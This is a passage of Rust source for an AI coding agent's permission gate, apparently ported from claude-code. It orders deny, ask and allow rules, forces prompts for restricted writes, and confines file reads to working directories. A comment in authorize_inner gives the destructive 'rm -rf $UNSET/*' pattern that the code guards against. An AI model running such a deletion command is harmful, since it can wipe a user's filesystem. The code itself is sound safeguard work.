        let result = match self.background_operator_ask(tool_name, input, &result) {
            Some(ask) => {
                *origin = ShellDecisionOrigin::WholeCommand;
                ask
            }
            None => result,
        };
        let result = if monitor_command && !matches!(result, PermissionResult::Deny { .. }) {
            if let Some(rule) = monitor_ask {
                ask_with_rule(rule, "Monitor")
            } else if !monitor_ask_requires_confirmation(&result) {
                match self.first_match(
                    &self.allow_rules,
                    &SOURCES_BY_PRIORITY,
                    "Monitor",
                    input,
                    false,
                    &[],
                ) {
                    Some(rule) if self.rule_is_available_in_mode(rule, mode) => {
                        allow_with_rule(rule)
                    }
                    _ => result,
                }
            } else {
                result
            }
        } else {
            result
        };
        // PERM.1 — DontAsk transform (claude-code `permissions.ts:503-517`):
        // applied LAST so no early-return ask escapes it. A remaining `ask`
        // becomes `deny`, EXCEPT for read-only / `AllowByDefault` tools — in TS
        // their own `checkPermissions` returns `allow` BEFORE this transform, so
        // they are never over-denied. Here the surviving `ask` is left for the
        // gate's read-only default ([`crate::policy_gate`]) to auto-allow.
        let result = if phase == PermissionCheckPhase::ToolCheck
            && *origin == ShellDecisionOrigin::ModeFallback
            && matches!(tool_name, "Bash" | "Shell")
            && shell_command::command_from_input(input).is_some()
        {
            match result {
                PermissionResult::Ask {
                    mut prompt,
                    pending_classifier_check,
                    metadata,
                    ..
                } => {
                    prompt.message = "This command requires approval".into();
                    PermissionResult::Ask {
                        reason: PermissionDecisionReason::Other {
                            reason: prompt.message.clone(),
                        },
                        prompt,
                        pending_classifier_check,
                        metadata,
                    }
                }
                other => other,
            }
        } else {
            result
        };
        if phase == PermissionCheckPhase::Execution
            && mode == PermissionMode::DontAsk
            && matches!(result, PermissionResult::Ask { .. })
            && !matches!(tool_default(tool_name), PromptDefault::AllowByDefault)
        {
            *origin = ShellDecisionOrigin::WholeCommand;
            return deny_with_mode(PermissionMode::DontAsk);
        }
        // RESTRICTED-01: settings/git/tool-configuration writes require a
        // person or the configured permission handler. Apply this after the
        // ordinary rule/mode walk so explicit deny/ask decisions retain their
        // original provenance, but no allow-like path (including bypass mode,
        // an allow rule, or a tool-local auto allowance) can skip the prompt.
        if self.restricted
            && self.is_restricted_protected_mutation(tool_name, input)
            && matches!(result, PermissionResult::Allow { .. })
        {
            *origin = ShellDecisionOrigin::WholeCommand;
            return ask_for_restricted_protected_mutation(tool_name, input);
        }
        // OUTSIDE-READS-01 (2.1.263 `sc`): `--restricted` and
        // `permissions.blockReadsOutsideWorkingDirectories` both confine the file
        // READ tools to the working directories, in EVERY permission mode — so
        // this runs after the mode walk, like RESTRICTED-01 above.
        if let Some(denial) = self.outside_working_dirs_denial(tool_name, input, &result) {
            *origin = ShellDecisionOrigin::WholeCommand;
            return denial;
        }
        attach_subcommand_results(result, *origin)
    }

    #[cfg(feature = "bash-ast")]
    fn shell_content_ask_compound_guards_pass(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
        analysis: &ShellCommandAnalysis,
    ) -> bool {
        if !shell_command::is_shell_tool(tool_name) {
            return false;
        }
        if shell_command::command_from_input(input).is_none() {
            return false;
        }
        let Some(crate::bash_ast_security::ParseForSecurityResult::Simple { commands }) =
            analysis.bash_ast.as_ref()
        else {
            return false;
        };
        if native_inline_shell_script_may_be_checked(analysis.bash_ast.as_ref()) {
            return false;
        }

        // Native N2e walks child decisions, then P5 path checks and sye inline
        // shell checks before its all-child-Allow return. A parent content Ask
        // returns earlier in Host authorize_inner, so re-run the same current
        // Host guard surfaces before allowing the AST aggregate to replace it.
        if Self::shell_overlength_bash_ask(tool_name, input).is_some()
            || Self::shell_dangerous_rm_variable_ask(tool_name, input, analysis.bash_ast.as_ref())
                .is_some()
        {
            return false;
        }
        if !self.shell_content_ask_command_guards_pass(tool_name, input, mode, analysis)
            || self
                .background_operator_ask(tool_name, input, &allow_compound())
                .is_some()
        {
            return false;
        }

        // The Native compound return is reached only after its simple-command
        // path, redirect, Bash-safety, and sed guards have run for the walked
        // children. The recovered Host AST is already a flattened list of
        // those simple commands; re-run the same guards with each original
        // command span as the input, without changing the parent text used by
        // the permission result or approval UI.
        for child in commands
            .iter()
            .filter(|child| !child.text.trim().is_empty())
        {
            let Some(child_input) =
                crate::source_input::with_generated_string_field(input, "command", &child.text)
            else {
                return false;
            };
            let child_analysis = analyze_shell_command(tool_name, &child_input);
            let Some(crate::bash_ast_security::ParseForSecurityResult::Simple { .. }) =
                child_analysis.bash_ast.as_ref()
            else {
                return false;
            };
            if native_inline_shell_script_may_be_checked(child_analysis.bash_ast.as_ref())
                || !self.shell_content_ask_command_guards_pass(
                    tool_name,
                    &child_input,
                    mode,
                    &child_analysis,
                )
            {
                return false;
            }
        }
        true
    }

    #[cfg(feature = "bash-ast")]
    fn shell_content_ask_command_guards_pass(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
        analysis: &ShellCommandAnalysis,
    ) -> bool {
        let Some(command) = shell_command::command_from_input(input) else {
            return false;
        };
        let sources = SOURCES_BY_PRIORITY;
        if let Some(roots) = self.roots.as_ref() {
            if self.dangerous_removal(command, roots).is_some() {
                return false;
            }
            if self.block_reads_outside_working_directories
                && crate::command_path_containment::check_code_on_stdin_read_block(command)
                    .is_some()
            {
                return false;
            }
            if self
                .output_redirect_deny(&sources, tool_name, command, roots)
                .is_some()
                || self
                    .input_redirect_deny(&sources, tool_name, command, roots)
                    .is_some()
                || self
                    .command_path_deny(&sources, tool_name, command, roots)
                    .is_some()
            {
                return false;
            }
            let read_block_dirs = self
                .block_reads_outside_working_directories
                .then(|| self.read_block_working_dirs(roots));
            let (start, additional) = self.shell_roots(roots);
            if crate::path_constraints::check_path_constraints(
                command,
                &start,
                &additional,
                read_block_dirs.as_deref(),
            )
            .is_some()
                || crate::command_path_containment::check_command_path_containment_with_read_denies(
                    command,
                    &start,
                    &additional,
                    self.block_reads_outside_working_directories
                        .then(|| self.read_block_working_dirs(roots))
                        .as_deref(),
                    self.native_read_deny_rules_active(),
                )
                .is_some()
            {
                return false;
            }
        }
        !self.is_restricted_protected_mutation(tool_name, input)
            && self
                .shell_bash_safety_ask(tool_name, input, analysis.bash_ast.as_ref())
                .is_none()
            && self
                .shell_sed_constraint_ask(tool_name, input, mode)
                .is_none()
    }

    #[allow(clippy::too_many_arguments)]
    fn with_shell_subcommand_results(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
        analysis: &ShellCommandAnalysis,
        result: PermissionResult,
        origin: ShellDecisionOrigin,
        phase: PermissionCheckPhase,
        tool_local_only: bool,
    ) -> PermissionResult {
        if origin == ShellDecisionOrigin::WholeCommand || !matches!(tool_name, "Bash" | "Shell") {
            return result;
        }
        let Some(producer) = analysis.reason_tree.as_ref() else {
            return result;
        };
        let Some(parent_command) = shell_command::command_from_input(input) else {
            return result;
        };
        let subcommands = match producer {
            ShellReasonTree::Pipeline(commands) | ShellReasonTree::Ast(commands) => commands,
            #[cfg(not(feature = "bash-ast"))]
            ShellReasonTree::TextFallback(commands) => commands,
        }
        .iter()
        .map(|command| command.trim().to_string())
        .filter(|command| !command.is_empty())
        .collect::<Vec<_>>();
        if subcommands.is_empty()
            || (subcommands.len() == 1
                && (phase != PermissionCheckPhase::ToolCheck
                    || result_behavior(&result) != PermissionBehavior::Allow))
        {
            return result;
        }

        let mut reasons: indexmap::IndexMap<String, Box<PermissionResult>> =
            indexmap::IndexMap::new();
        let mut non_allow_count = 0;
        let mut preliminary_ask = None;
        for command in subcommands {
            let Some(child_input) =
                crate::source_input::with_generated_string_field(input, "command", &command)
            else {
                return result;
            };
            // Parser-derived pipeline segments are strict source slices around
            // pipe tokens, and AST child commands are source spans. They must
            // shrink before another tree-producing walk is allowed. A
            // non-shrinking span still gets its full permission decision, but
            // as a leaf; this exact progress guard replaces the old arbitrary
            // fixed recursion-depth cutoff.
            let allow_nested_tree = command.len() < parent_command.trim().len();
            let mut child_origin = ShellDecisionOrigin::Preliminary;
            let child = self.authorize_with_mode_inner(
                tool_name,
                &child_input,
                mode,
                allow_nested_tree,
                &mut child_origin,
                phase,
                tool_local_only,
            );
            if result_behavior(&child) != PermissionBehavior::Allow {
                non_allow_count += 1;
            }
            if result_behavior(&child) == PermissionBehavior::Ask
                && child_origin != ShellDecisionOrigin::ModeFallback
                && preliminary_ask.is_none()
            {
                preliminary_ask = Some(child.clone());
            }
            let replace_existing = reasons.get(&command).is_some_and(|existing| {
                replace_duplicate_child(producer, result_behavior(&result), existing, &child)
            });
            if !reasons.contains_key(&command) || replace_existing {
                // IndexMap replacement keeps the first occurrence's order.
                reasons.insert(command, Box::new(child));
            }
        }
        // a6t returns its sole fast Ask directly when every other Ot result
        // allows. An unmatched command is passthrough in Ot, represented by
        // ModeFallback here, and therefore still belongs to the general tree.
        // m6o pipelines always retain their tree, including a single Ask part.
        let ast_compound = matches!(producer, ShellReasonTree::Ast(_));
        #[cfg(not(feature = "bash-ast"))]
        let ast_compound = ast_compound
            || (matches!(producer, ShellReasonTree::TextFallback(_))
                && !parent_command.contains('|'));
        if ast_compound
            && result_behavior(&result) == PermissionBehavior::Ask
            && non_allow_count == 1
        {
            if let Some(ask) = preliminary_ask {
                return ask;
            }
        }
        // Native a6t can return an AST child Deny over a parent content-Ask,
        // so reconcile child Deny for mode fallbacks and matched content-rule
        // asks. All-child Allow requires a separate current Host guard pass for
        // a content Ask, which otherwise returns before dangerous-removal,
        // path, Bash-safety, sed, and background checks. ModeFallback already
        // proves the ordered guard walk completed. Pipeline aggregation keeps
        // its existing m6o behavior.
        #[cfg(feature = "bash-ast")]
        let parent_content_ask_guards_passed = ast_compound
            && matches!(producer, ShellReasonTree::Ast(_))
            && matches!(
                result_reason(&result),
                PermissionDecisionReason::MatchedRule { rule }
                    if rule.value.rule_content.is_some()
            )
            && self.shell_content_ask_compound_guards_pass(tool_name, input, mode, analysis);
        #[cfg(not(feature = "bash-ast"))]
        let parent_content_ask_guards_passed = false;
        let host_safety_guards_passed =
            origin == ShellDecisionOrigin::ModeFallback || parent_content_ask_guards_passed;
        let ast_ask_can_be_reconciled = host_safety_guards_passed
            || matches!(
                result_reason(&result),
                PermissionDecisionReason::MatchedRule { rule }
                    if rule.value.rule_content.is_some()
            );
        if ast_compound
            && ast_ask_can_be_reconciled
            && result_behavior(&result) == PermissionBehavior::Ask
            && !reasons.is_empty()
        {
            if reasons
                .values()
                .any(|child| result_behavior(child) == PermissionBehavior::Deny)
            {
                return result_reason_with_subcommands(
                    deny_with_mode(mode),
                    reasons,
                    producer,
                    input,
                    tool_name,
                );
            }
            if host_safety_guards_passed
                && reasons
                    .values()
                    .all(|child| safe_ast_child_allow_result(child))
            {
                return result_reason_with_subcommands(
                    allow_compound(),
                    reasons,
                    producer,
                    input,
                    tool_name,
                );
            }
        }
        if reasons.is_empty() || !tree_matches_parent(result_behavior(&result), &reasons) {
            return result;
        }
        // A direct whole-command citation can differ from Native's actual
        // nested producer: `m6o`/`a6t` check children, then `Pst` projects the
        // first same-behavior child rule. Preserve only the explicitly retained
        // roots=None content-rule contract; otherwise expose the real child
        // tree and let existing Mod projection walk it.
        if preserve_rootless_content_rule(&result, self.roots.is_some()) {
            return result;
        }
        result_reason_with_subcommands(result, reasons, producer, input, tool_name)
    }

    /// PARITY 2.1.263 `BK(path, input, forms, opts)` — the read-side filesystem
    /// ALLOWANCE walk, restricted to the carve-outs that survive under the read
    /// block. This is what `sc`'s `ruleCheck().behavior === "allow"` escape
    /// actually consults — **not** the permission allow-rule bucket.
    ///
    /// Under the block the oracle computes `k = remoteSurface || restricted ||
    /// blockOutsideReads`, and the `!k`-gated carve-outs (agent memory, tasks,
    /// teams) are therefore SUPPRESSED. What remains reachable here is the
    /// `readBlockFence && !restricted` group:
    ///
    /// ```js
    /// if (o?.readBlockFence && !o.restricted) {
    ///   if (d === Ne(be(),"CLAUDE.md")) return De(t,"The user memory file is allowed for reading");
    ///   for (let F of ["skills","plugins","rules","agents","commands"]) {
    ///     let V = Ne(be(),F)+Re;
    ///     if (d === V.slice(0,-1) || d.startsWith(V)) return De(t,`User ${F} files are allowed for reading`);
    ///   }
    /// }
    /// ```
    ///
    /// `be()` is the config home (`~/.lingxi` here). The group is gated on
    /// `!restricted`, so `--restricted` gets no fence carve-out.
    ///
    /// The live host supplies plan files and session allowances for tool
    /// results, project temp, and background-job `tmp/`. Native also has a
    /// current-session scratchpad allowance and bundled skill-reference
    /// allowance; this policy snapshot does not currently receive those roots,
    /// so those two cases remain a Native-parity gap.
    fn read_block_allowance(&self, path: &Path, roots: &FsRoots) -> Option<String> {
        if !self.restricted && !self.block_reads_outside_working_directories {
            return None;
        }
        // Plan files and configured session read allowances survive both
        // `--restricted` and the read block (oracle `XY` is not gated on
        // `!restricted`). The live boot producer supplies tool results,
        // project temp, and background-job `tmp`; scratchpad is not yet
        // supplied here.
        if let Some(plan_files) = self.plan_files.as_ref() {
            if plan_files.matches(path, Some(roots.cwd.as_path()), true) {
                return Some(crate::plan_files::PLAN_FILE_READ_ALLOW_REASON.to_string());
            }
        }
        for allowance in &self.session_read_allowances {
            if allowance.covers(path) {
                return Some(allowance.reason.clone());
            }
        }
        // `readBlockFence && !restricted`: config-home memory / skills / …
        if self.restricted || !self.block_reads_outside_working_directories {
            return None;
        }
        if path == roots.lingxi_home.join("CLAUDE.md") {
            return Some("The user memory file is allowed for reading".to_string());
        }
        for dir in ["skills", "plugins", "rules", "agents", "commands"] {
            let base = roots.lingxi_home.join(dir);
            if path == base || path.starts_with(&base) {
                return Some(format!("User {dir} files are allowed for reading"));
            }
        }
        None
    }

    /// PARITY 2.1.263 `Pmo` — under the read block, a command the shell parser
    /// CANNOT analyse escalates to the `zU` ask instead of the ordinary
    /// bash-safety ask, because an unanalysable command could read anywhere:
    ///
    /// ```js
    /// if (o.blockReadsOutsideWorkingDirectories === !0 && !(jS(e) && Nz())) return zU(p.reason);
    /// ```
    ///
    /// `jS(e) && Nz()` is the sandbox escape — a command that WOULD be
    /// sandbox-wrapped is exempt, since the sandbox fences its reads anyway.
    /// `jS(e)` is [`crate::sandbox_auto_allow::SandboxAutoAllowConfig::would_sandbox`];
    /// `Nz()` (`Wmt() && tVe()`) has no port-side equivalent, so the exemption is
    /// applied on `would_sandbox` alone. With no sandbox runtime wired (the
    /// default) nothing is exempt, which is the STRICTER direction.
    #[cfg(feature = "bash-ast")]
    fn read_block_unanalyzable_ask(
        &self,
        tool_name: &str,
        command: &str,
        reason: &str,
    ) -> Option<PermissionResult> {
        if !self.block_reads_outside_working_directories {
            return None;
        }
        if self
            .sandbox_runtime
            .as_ref()
            .is_some_and(|sandbox| sandbox.would_sandbox(command))
        {
            return None;
        }
        Some(crate::read_block::ask_unanalyzable(tool_name, reason))
    }

    /// PARITY 2.1.263 `sc(e,t,r,o,d,p)` — the file-tool working-directory
    /// confinement. Two triggers share one function:
    ///
    /// ```js
    /// if (Bh(path, ctx, forms, workingDirs) || ruleCheck().behavior === "allow") return null;
    /// return {behavior:"deny",
    ///         message:`${path} is outside ${[...workingDirs].join(", ")}; ${why.why}`,
    ///         decisionReason:{type:"other", reason: why.reason}}
    /// ```
    ///
    /// called as `ctx.restricted ? ic : Ep` with
    /// `ctx.blockReadsOutsideWorkingDirectories ? mEt(ctx) : rb(ctx)`.
    ///
    /// 🚨 `ruleCheck()` is [`Self::read_block_allowance`] (`BK`), **not** the
    /// permission allow-rule bucket. In the oracle's read gate the order is
    /// `deny rules → sc → allow rules`, so an `sc` denial short-circuits before
    /// any allow rule is consulted: **an explicit `Read(<path>)` allow rule does
    /// NOT escape the block.** A `Deny` from the ordinary walk keeps its own
    /// provenance and is left alone.
    fn outside_working_dirs_denial(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        result: &PermissionResult,
    ) -> Option<PermissionResult> {
        if !self.restricted && !self.block_reads_outside_working_directories {
            return None;
        }
        // The oracle gates this on the READ path (`checkReadPermissionForTool`);
        // the schema names Read/Grep/Glob/LSP, which is exactly `Reader`.
        if file_tool_kind(tool_name) != FileToolKind::Reader {
            return None;
        }
        // Deny rules already ran and win with their own reason.
        if matches!(result, PermissionResult::Deny { .. }) {
            return None;
        }
        let roots = self.roots.as_ref()?;
        let raw = input_path_for_tool(tool_name, input, roots)?;
        let path = crate::filesystem::expand_path(&raw, roots);
        // `ruleCheck().behavior === "allow"` — the filesystem allowance walk.
        if self.read_block_allowance(&path, roots).is_some() {
            return None;
        }
        let working_dirs = if self.block_reads_outside_working_directories {
            self.read_block_working_dirs(roots)
        } else {
            self.all_working_dirs(roots)
        };
        if crate::filesystem::path_in_allowed_working_path(&path, &working_dirs, roots) {
            return None;
        }
        // `${e} is outside ${[...p].join(", ")}; ${d.why}`
        let listed = working_dirs
            .iter()
            .map(|dir| dir.display().to_string())
            .collect::<Vec<_>>()
            .join(", ");
        let (why, reason) = if self.restricted {
            (RESTRICTED_OUTSIDE_WHY, RESTRICTED_OUTSIDE_REASON)
        } else {
            (READ_BLOCK_WHY, OUTSIDE_READS_BLOCKED_REASON)
        };
        Some(PermissionResult::Deny {
            reason: PermissionDecisionReason::Other {
                reason: reason.to_string().into(),
            },
            explanation: Some(format!("{} is outside {listed}; {why}", path.display()).into()),
            metadata: PermissionMetadata::default(),
        })
    }

    /// Copy acknowledged permissions into an independent conversation policy.
    /// Rules and host restrictions are preserved; denial counters start fresh.
    #[must_use]
    pub fn fork_independent(&self, mode: PermissionMode) -> Self {
        let mut policy = self.clone_with_live_state(
            self.allow_rules.clone(),
            self.deny_rules.clone(),
            self.ask_rules.clone(),
            self.additional_working_dirs.clone(),
        );
        policy.mode = mode;
        policy.denial_tracking = Mutex::new(DenialTrackingState::default());
        policy.physical_permission_patterns = Default::default();
        policy
    }

    /// A Local App receives managed policy and global user restrictions,
    /// without the creating chat's grants, project context, extra directories,
    /// bypass mode or remembered session decisions.
    #[must_use]
    pub fn fork_app_invocation(&self, roots: FsRoots) -> Self {
        let managed = PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::Managed);
        let rules = [&self.allow_rules, &self.deny_rules, &self.ask_rules]
            .into_iter()
            .flat_map(|rules| rules.get(&managed).into_iter().flatten().cloned())
            .chain(
                [&self.deny_rules, &self.ask_rules]
                    .into_iter()
                    .flat_map(|rules| {
                        rules
                            .get(&PermissionRuleSource::Settings(
                                lingxi_core::types::SettingsScope::User,
                            ))
                            .into_iter()
                            .flatten()
                            .cloned()
                    }),
            );
        // Starting from a new policy also drops plan-file carve-outs, transient
        // read allowances, command clamps and interactive session state.
        let mut policy = Self::from_rules_confined(PermissionMode::Default, rules, false);
        policy.mode = PermissionMode::Default;
        policy.roots = Some(roots);
        policy.bypass_permissions_available = false;
        policy.restricted = true;
        policy.denial_tracking = Mutex::new(DenialTrackingState::default());
        policy
    }

    /// Clone this policy, replacing only the live-mutable rule/working-dir
    /// state a host `updatedPermissions` payload can change mid-session.
    ///
    /// Used by the permission gate's in-memory live overlay so a session sees
    /// rule/directory updates immediately without mutating the shared boot
    /// policy structure.
    #[must_use]
    pub(crate) fn clone_with_live_state(
        &self,
        allow_rules: HashMap<PermissionRuleSource, Vec<PermissionRule>>,
        deny_rules: HashMap<PermissionRuleSource, Vec<PermissionRule>>,
        ask_rules: HashMap<PermissionRuleSource, Vec<PermissionRule>>,
        additional_working_dirs: AdditionalWorkingDirs,
    ) -> Self {
        Self {
            mode: self.mode,
            allow_rules,
            deny_rules,
            ask_rules,
            denial_tracking: Mutex::new(
                *self
                    .denial_tracking
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()),
            ),
            bypass_killswitch_active: self.bypass_killswitch_active,
            restricted: self.restricted,
            auto_mode_disabled: self.auto_mode_disabled,
            bypass_permissions_available: self.bypass_permissions_available,
            remote_mcp_server_policy_bypass_exempt: self.remote_mcp_server_policy_bypass_exempt,
            roots: self.roots.clone(),
            shell_cwd: self.shell_cwd.clone(),
            physical_permission_patterns: self.physical_permission_patterns.clone(),
            stripped_dangerous: self.stripped_dangerous.clone(),
            stripped_positions: self.stripped_positions.clone(),
            additional_working_dirs,
            block_reads_outside_working_directories: self.block_reads_outside_working_directories,
            tool_aliases: self.tool_aliases.clone(),
            mcp_deny_aliases: self.mcp_deny_aliases.clone(),
            sandbox_runtime: self.sandbox_runtime.clone(),
            pwsh_parser: self.pwsh_parser.clone(),
            plan_files: self.plan_files.clone(),
            allow_managed_permission_rules_only: self.allow_managed_permission_rules_only,
            classify_all_shell: self.classify_all_shell,
            bash_command_clamps: self.bash_command_clamps.clone(),
            apply_auto_mode_restrictions: self.apply_auto_mode_restrictions,
            interactive_session: self.interactive_session,
            session_read_allowances: self.session_read_allowances.clone(),
        }
    }

    /// Rule + mode evaluation producing the pre-`DontAsk`-transform result.
    /// See [`Self::authorize_with_mode`] for the public contract and the
    /// evaluation order; that wrapper applies the `DontAsk` ask→deny transform.
    ///
    /// `mode` is the EFFECTIVE mode to evaluate against — the policy's boot
    /// [`Self::mode`] for [`Self::authorize`], or a caller-supplied mode (e.g.
    /// [`PermissionMode::Plan`] for the gate's live plan-mode path). Every
    /// mode-driven layer below reads this parameter, NOT `self.mode`, so the
    /// whole mode-fallback chain honors the effective mode.
    // This is the central precedence dispatcher; it grows by one short branch
    // per faithfully-ported claude-code gate layer (the 2c bash-safety branch
    // tipped it one line past the pedantic 100-line cap). Each layer is already
    // a thin call into a dedicated helper; further splitting the ordered walk
    // would obscure the 1:1 TS precedence it documents.
    #[allow(clippy::too_many_lines, clippy::too_many_arguments)]
    fn authorize_inner(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
        shell_analysis: &ShellCommandAnalysis,
        origin: &mut ShellDecisionOrigin,
        tool_local_only: bool,
    ) -> PermissionResult {
        let sources = SOURCES_BY_PRIORITY;
        #[cfg(feature = "bash-ast")]
        let bash_ast = &shell_analysis.bash_ast;
        let shell_ast_rule_candidates = shell_analysis.rule_candidates.as_slice();

        // Precedence mirrors claude-code's real decision fn `mSm`
        // (offset ~205931956). The KEY invariant (R-D1): the ENTIRE deny phase
        // (tool-wide + content) runs before ANY ask, so a `deny` rule can never be
        // downgraded to an `ask`. The mSm order is:
        //   1a tool-wide deny  (`B3t` → `SIo`, ruleContent===void 0)
        //   1b content deny    (`K5t(...,"deny")`)
        //   1c tool-wide ask   (`EIo` → `SIo`, ruleContent===void 0)
        //   → e.checkPermissions(...) runs; ONLY a `deny` verdict short-circuits
        //     (`if(l?.behavior==="deny")return l`)
        //   1d content ask     (`K5t(...,"ask")`)  — mSm step 5
        //   → the checkPermissions ASK verdicts (dangerous rm/path/safety) are
        //     returned (mSm step 6), then its ALLOW verdicts (sandbox auto-allow,
        //     read-only, exact-allow) via the allow walk / mode.
        // Because LingXi's per-tool guards below (sandbox-auto-allow,
        // dangerous-removal, path-constraint, exact-allow, bash-safety) emit only
        // ALLOW or ASK verdicts (never `deny` — deny rules are the explicit walks
        // here), and content ask BEATS a checkPermissions allow/ask (mSm step 5
        // precedes step 6/7), content ask must sit BEFORE that guard block — i.e.
        // right after the deny phase + tool-wide ask. (Locked by
        // `read_only_ask_rule_still_asks` + `sandbox_auto_allow_ask_rule_still_asks`,
        // where a content ask wins over the read-only / sandbox auto-allow.)
        // 1a. Tool-wide deny.
        if let Some(rule) = self.first_match(
            &self.deny_rules,
            &sources,
            tool_name,
            input,
            false,
            shell_ast_rule_candidates,
        ) {
            *origin = ShellDecisionOrigin::WholeCommand;
            if tool_name == "Read" {
                return deny_with_read_rule(rule, input);
            }
            return deny_with_rule(rule);
        }
        // 1b. Content deny — runs as part of the deny phase, BEFORE any ask, so
        //     a `deny:[Bash(rm:*)]` is honored even when `ask:[Bash]` is also set
        //     (mSm: `K5t(...,"deny")` precedes the tool-wide ask `EIo`). This is
        //     the R-D1 fix: previously tool-wide ask walked before content deny,
        //     downgrading a deny to an ask.
        let content_deny =
            if file_tool_kind(tool_name) == FileToolKind::Reader && self.roots.is_some() {
                self.first_match(
                    &self.deny_rules,
                    &sources,
                    tool_name,
                    input,
                    true,
                    shell_ast_rule_candidates,
                )
                .or_else(|| self.first_read_deny_match(&sources, tool_name, input))
            } else {
                self.first_match(
                    &self.deny_rules,
                    &sources,
                    tool_name,
                    input,
                    true,
                    shell_ast_rule_candidates,
                )
            };
        if let Some(rule) = content_deny {
            if tool_name == "Read" {
                return deny_with_read_rule(rule, input);
            }
            return deny_with_rule_content(rule, tool_name, input);
        }
        // 1c. Tool-wide ask (`EIo`). SBXASK-01 / SBX-ASKWIDE-03: the matched
        //     TOOL-WIDE ask rule is EXEMPTED for Bash when the sandbox auto-allow
        //     would apply — claude-code `Qot`/`U1g`:
        //       `y = e.name===$o && isSandboxingEnabled() &&
        //            isAutoAllowBashIfSandboxedEnabled() && C6(t);
        //        if(!y) return {behavior:"ask", ...}`.
        //     When exempt, the ask is skipped and control falls through so the
        //     1d sandbox auto-allow layer can decide. Content ask rules (1d) keep
        //     asking (matches `zOg`, whose internal re-check still asks on a
        //     matching ask rule). [`Self::shell_sandbox_auto_allows`] is the C6
        //     analogue (shell-tool + sandbox enabled + auto-allow + would-sandbox)
        //     and is inert (`false`) when no sandbox runtime is wired.
        if let Some(rule) = self.first_match(
            &self.ask_rules,
            &sources,
            tool_name,
            input,
            false,
            shell_ast_rule_candidates,
        ) {
            let remote_policy_bypass = self.remote_mcp_server_policy_bypass_exempt
                && mode == PermissionMode::BypassPermissions
                && rule.source == PermissionRuleSource::McpServerPolicy;
            if !tool_local_only
                && !remote_policy_bypass
                && (mode == PermissionMode::Plan
                    || !self.shell_sandbox_auto_allows(tool_name, input))
            {
                *origin = ShellDecisionOrigin::WholeCommand;
                // 2.1.318 `Ybn`: an ask rule still runs the tool's check.
                // Its deny wins, and its richer ask keeps the rule separately.
                // Whole-tool grants and bypass belong to the outer resolver
                // and cannot erase a tool-local objection during this probe.
                let mut local_origin = ShellDecisionOrigin::Preliminary;
                let checked = self.authorize_with_mode_inner(
                    tool_name,
                    input,
                    mode,
                    true,
                    &mut local_origin,
                    PermissionCheckPhase::ToolCheck,
                    true,
                );
                return match checked {
                    denied @ PermissionResult::Deny { .. } => denied,
                    PermissionResult::Ask {
                        reason,
                        prompt,
                        pending_classifier_check,
                        mut metadata,
                    } if local_origin != ShellDecisionOrigin::ModeFallback => {
                        metadata.permission_suggestions = None;
                        metadata.matched_ask_rule = Some(rule.clone());
                        PermissionResult::Ask {
                            reason,
                            prompt,
                            pending_classifier_check,
                            metadata,
                        }
                    }
                    _ => ask_with_rule(rule, tool_name),
                };
            }
        }
        // 1c'. `bashCommandClamp` (NEW in 2.1.238). The clamp denials are the
        //     Bash / PowerShell / Monitor-websocket tools' OWN `checkPermissions`
        //     verdicts (`M8n` / `Wfm` / `Jkf`), so they sit at the
        //     `e.checkPermissions(...)` slot of the `mSm` walk: AFTER the
        //     tool-wide deny, content deny and tool-wide ask walks, and BEFORE
        //     the content-ask walk (mSm step 5) — `if(l?.behavior==="deny")
        //     return l` short-circuits there. A clamp therefore cannot be
        //     defeated by an ask rule, and an explicit deny rule still wins.
        //     INERT unless a `bash_command_clamp` layer was folded in for this
        //     call ([`Self::bash_command_clamps`] is empty otherwise).
        if let Some(denied) = self.bash_command_clamp_deny(tool_name, input) {
            *origin = ShellDecisionOrigin::WholeCommand;
            return denied;
        }
        // 1d. Content ask (`K5t(...,"ask")`, mSm step 5) — a matching content ask
        //     rule prompts. Placed AFTER the deny phase but BEFORE the per-tool
        //     guards below, because content ask BEATS the guards' allow/ask
        //     verdicts (sandbox auto-allow, read-only allow, exact-allow). The
        //     gate's read-only default may still auto-allow, but the rule is
        //     honored.
        if let Some(rule) = self.first_match(
            &self.ask_rules,
            &sources,
            tool_name,
            input,
            true,
            shell_ast_rule_candidates,
        ) {
            return ask_with_rule(rule, tool_name);
        }
        // 1e. POSSIBLY-EMPTY `$VAR` REMOVAL FORCED-ASK (claude-code 2.1.205 `GIu`,
        //     run inside the too-complex bash-checker branch `hHg`, bin
        //     @219788895). An `rm`/`rmdir` whose target is a possibly-empty
        //     variable path (`rm -rf $UNSET/*` → `rm -rf /*` when unset/empty)
        //     ALWAYS asks with a byte-locked SafetyCheck message
        //     (`classifier_approvable:false`) and CANNOT be auto-allowed by ANY
        //     rule. ORDER (1:1 with `hHg`, which runs `GIu` after the deny walks
        //     and BEFORE honoring any exact/prefix allow): this sits AFTER the
        //     deny + tool-wide/content ask walks and BEFORE the sandbox
        //     auto-allow (1d), the dangerous-removal / path guards (2/2b/2b'),
        //     the exact-match allow short-circuit (2c-exact), and the allow walk
        //     — so an exact `Bash(rm -rf $UNSET/*)` rule cannot bypass it.
        //     Gated on the AST `TooComplex` verdict (feature `bash-ast`) to
        //     mirror the too-complex branch: a parseable, resolvable-variable
        //     command (`A=/tmp; rm -rf $A/*`) is NOT force-asked here. Roots-
        //     independent, matching `GIu`'s raw text scan.
        // EDIT-READDENY-02: an Edit-family (Editor-kind) call whose target is
        //     covered by a Read deny rule (`CZn`) ASKS with the byte-locked
        //     errorCode-13 message. Runs after the deny/ask rule walks (an
        //     explicit Edit deny already returned) and is bypass-immune (CC's
        //     `validateInput` runs regardless of permission mode) — this
        //     protects a read-denied file from being edited, so it must not be
        //     overridable by an allow rule / bypass. Roots-gated.
        if file_tool_kind(tool_name) == FileToolKind::Editor
            && self.edit_covered_by_read_deny(tool_name, input)
        {
            return ask_edit_read_deny_covered(tool_name);
        }
        // PLAN-FILE-01 (2.1.266 `LZe` @351498 / the read resolver @352778): the
        //     session's own plan file is ALLOWED for reading and writing. Order
        //     is load-bearing — upstream places both allows after the edit
        //     deny/ask rule walks but BEFORE the write safety check and the
        //     plan-mode mutation ask, so the plan file stays writable even
        //     though LingXi's default plans directory
